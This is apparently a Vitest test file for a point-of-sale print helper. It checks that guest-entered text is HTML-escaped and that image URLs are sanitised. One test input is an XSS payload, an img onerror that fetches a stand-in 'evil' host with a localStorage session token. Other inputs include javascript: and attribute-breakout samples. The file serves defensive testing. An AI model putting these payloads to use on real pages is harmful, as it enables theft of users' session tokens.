/** Print-window escaping used by the POS cashier and the waiter app. */
import { readFileSync } from "node:fs";
import path from "node:path";
import { describe, expect, it } from "vitest";
import { esc, safeUrl, wifiAlreadyPrinted } from "../../../maison-hd/src/lib/print-html";

describe("print-html", () => {
  it("escapes guest-controlled text", () => {
    expect(esc(`<img src=x onerror="fetch('//evil?'+localStorage.hms_token)">`))
      .toBe("&lt;img src=x onerror=&quot;fetch(&#39;//evil?&#39;+localStorage.hms_token)&quot;&gt;");
    expect(esc(null)).toBe("");
    expect(esc(5)).toBe("5");
  });
  it("allows only safe image URLs", () => {
    expect(safeUrl("https://cdn.example/logo.png")).toBe("https://cdn.example/logo.png");
    expect(safeUrl("/api/storage/objects/1")).toBe("/api/storage/objects/1");
    expect(safeUrl("javascript:alert(1)")).toBe("");
    expect(safeUrl("//evil.example/x")).toBe("");
    expect(safeUrl('https://x/" onerror="alert(1)')).toBe("https://x/&quot; onerror=&quot;alert(1)");
  });
  it("does not print Wi-Fi twice", () => {
    expect(wifiAlreadyPrinted("MaisonGuest", "Wi-Fi: MaisonGuest / 12345678")).toBe(true);
    expect(wifiAlreadyPrinted("MaisonGuest", "Дякуємо!", null)).toBe(false);
    expect(wifiAlreadyPrinted("", "anything")).toBe(false);
  });
  it("waiter app uses the same helper", () => {
    const root = path.resolve(__dirname, "../../..");
    expect(readFileSync(path.join(root, "waiter/src/lib/print-html.ts"), "utf8"))
      .toBe(readFileSync(path.join(root, "maison-hd/src/lib/print-html.ts"), "utf8"));
  });
});
